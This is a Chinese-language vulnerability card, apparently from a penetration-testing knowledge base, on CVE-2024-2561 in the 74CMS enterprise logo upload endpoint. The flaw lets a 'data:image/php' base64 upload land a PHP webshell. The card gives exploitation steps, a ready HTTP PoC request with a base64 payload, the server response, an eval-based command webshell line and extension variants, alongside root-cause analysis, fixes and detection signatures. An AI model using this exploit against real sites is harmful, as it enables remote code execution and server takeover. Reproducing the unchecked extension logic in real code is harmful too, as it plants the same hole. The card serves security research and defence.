---
id: web-generic-file-upload-74cms-company-logo-data-uri-php-webshell
title: 74CMS 企业会员 Logo 接口 sendCompanyLogo：data URI 的 image/php 子类型被拼成 .php 后缀，base64 内容写入 upload/company_logo 并回显路径 getshell（CVE-2024-2561）
type: scenario
domain: web
path: web/generic/file-upload
technique: 74cms-company-logo-data-uri-subtype-webshell
tags:
- php
- file-upload
- base64
- data-uri
- mime-type
- webshell
- rce
- 74cms
- cms
- authenticated
cve:
- CVE-2024-2561
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1075
  verified_at: '2026-12-11T20:22:13+08:00'
  notes: 已对照原文与8张图片核对；sendCompanyLogo正则取image/(\w+)子类型拼扩展名、file_put_contents写upload/company_logo/100/time.php、响应回显file_url与原文一致；企业会员可自助注册；affected_versions原文未给版本号故未填；CVE-2024-2561来自原文文末参考的第三方CVE PoC文档，已在卡内注明出处；未在本机复现
url: /docs/web/generic/file-upload/web-generic-file-upload-74cms-company-logo-data-uri-php-webshell/
draft: false
kb_aliases:
- 74CMS getshell
- sendCompanyLogo 任意文件上传
- 74cms 企业 logo webshell
- data:image/php;base64
- imgBase64 上传
- CVE-2024-2561
---

## 一句话结论

74CMS（骑士人才系统 SE）企业会员的“企业 Logo”上传接口 `sendCompanyLogo` 用正则 `^(data:\s*image\/(\w+);base64,)` 解析前端提交的 `imgBase64`，把捕获到的 MIME 子类型直接拼成文件扩展名；提交 `data:image/php;base64,<PHP 代码 base64>` 时服务端生成 `upload/company_logo/100/<time>.php` 并写入解码内容，响应还会回显 `file_url`，企业会员账号（可自助注册）登录后即可直接落地 WebShell；该问题对应 CVE-2024-2561（编号来自原文文末参考的第三方 CVE PoC 文档，正文未直接写出 CVE 号）。

## 原理

- **入口与鉴权**：接口位于会员侧的 `application/v1_0/controller/company/Index.php`，控制器 `_initialize()` 调用 `checkLogin(1)`，要求“企业会员”类型登录；企业会员可自助注册（`/member/reg/company`），因此认证门槛很低，不算有效的安全边界。
- **客户端可控扩展名**：`sendCompanyLogo()` 读取 `imgBase64` 后只用 `preg_match('/^(data:\s*image\/(\w+);base64,/', $imgBase64, $res)` 取 `$res[2]` 作为 `$type`。`\w+` 接受 `php`、`phtml` 等任意单词，代码随后以 `$new_file = "upload/company_logo/" . $company_id . '/' . time() . '.' . $type` 命名——即“客户端声明的图片 MIME 子类型”被直接当成扩展名，没有任何图片类型白名单。
- **内容未校验**：`file_put_contents($new_file, base64_decode(str_replace($res[1], '', $imgBase64)))` 把 data URI 前缀剔除后的 base64 内容原样解码写入，不检查魔术字节/`getimagesize`，因此写入的完全可以是 PHP 代码。
- **落盘位置在 Web 根**：`upload/company_logo/100/` 位于 Web 可访问目录（`$company_id` 在此版本硬编码为 100），Apache/PHP 按 `.php` 后缀解析；文件名虽含 `time()` 不可预知，但接口在响应 `file_url` 中直接回显完整路径（`config('global_config.sitedomain').'/'.$new_file`），无需猜测。
- **利用本质**：把“data URI 的 image 子类型”当作可信文件类型，是“信任客户端声明类型”的典型错误；配套的 `uploadfile` 表记录只是附带数据，不影响文件落地。
- **修复思路**：服务端把子类型映射到固定白名单（jpeg/jpg/png/gif），并用 `getimagesizefromstring` 校验解码内容确为图片后再写盘；上传目录禁止脚本解析。

## 触发条件

- 目标为 74CMS（骑士人才系统 SE）对应版本，企业会员相关接口 `/v1_0/company/index/sendCompanyLogo` 可达（原文为“最新版本”，未给出具体版本号）。
- 攻击者拥有企业会员账号（可自行注册）并完成登录（请求带 User-Token/会话）。
- `upload/company_logo/` 目录可写且位于 Web 根内，服务器按 `.php` 后缀解析该目录（原文 PHP 7.3.4 + phpstudy 环境满足）。
- PHP 未禁用 `file_put_contents`/`base64_decode`；命令执行能力另受 `disable_functions` 影响，但 Webshell 落地不受限。

## 利用步骤

1. 访问 `/member/reg/company` 注册企业会员账号并登录，获得会话/`User-Token`。
2. 进入企业资料“企业 Logo”上传位置，抓取 `sendCompanyLogo` 请求，确认参数为 `imgBase64` 的 data URI。
3. 构造 `imgBase64=data:image/php;base64,<base64(PHP代码)>`（如 `<?php phpinfo();?>` 的 base64），POST 到 `/v1_0/company/index/sendCompanyLogo`。
4. 从 JSON 响应读取 `data.file_url`（形如 `.../upload/company_logo/100/<time>.php`）。
5. 访问该 URL 验证代码执行（原文以 phpinfo 页面验证），随后替换为命令执行/文件管理型 Webshell 并按需连接。
6. 清理上传文件与账号。

## PoC

```http
POST /v1_0/company/index/sendCompanyLogo HTTP/1.1
Host: target
User-Token: <企业会员会话/Token>
Content-Type: application/x-www-form-urlencoded

imgBase64=data:image/php;base64,PD9waHAgcGhwaW5mbygpOw==
```

响应：

```json
{"code":200,"message":"生成成功","data":{"file_id":"5","file_url":"http://target/upload/company_logo/100/1739857xxx.php"}}
```

访问 `file_url` 即执行 `<?php phpinfo();?>`；如需命令执行可写入 `<?php eval($_POST['cmd']);?>` 等载荷（原文仅以 phpinfo 验证写入与解析）。

## 变体与关联

- 子类型变体：`phtml`、`php5`、`php7` 等服务器会解析的后缀；`\w+` 不允许 `+`/`.`，故 `svg+xml` 不会被捕获为扩展名。
- 若服务端后续版本增加图片内容校验，可改“图片马 + 解析/包含链”，或寻找其它仍用客户端 MIME 作扩展名的上传点。
- 同类模式参见 [[web-generic-file-upload-base64-data-uri-subtype-php-webshell]]（通用 `uploadbase64.php` 未授权版本，同一正则缺陷）；本卡为 74CMS 产品内的具体实例，入口、鉴权前置与企业会员注册流程不同。
- 关联：[[web-generic-file-upload-imageio-polyglot-arbitrary-extension]]、[[web-php-framework-74cms-assign-resume-tpl-fetch-e-log-poison-include-rce]]（同产品其它 RCE 链）。

## 检测与防御

- 修复：MIME 子类型白名单映射扩展名（image/jpeg→jpg、image/png→png 等），对解码内容做 `getimagesizefromstring`/finfo 真实类型校验；上传文件名服务端随机生成且强制安全后缀。
- 加固：上传目录移出 Web 根或禁止脚本执行（Apache/Nginx 关闭该目录 PHP 解析）；企业资料上传接口增加 CSRF 与频率限制。
- 检测：请求体 `imgBase64` 出现 `data:image/php`、`data:image/phtml` 等非图片子类型；`upload/company_logo/` 下新增 `.php` 文件；对上传后文件的直接访问与 Webshell 连接特征。
- 响应：删除恶意文件、检查上传表记录与访问日志、轮换可能泄露的凭据。
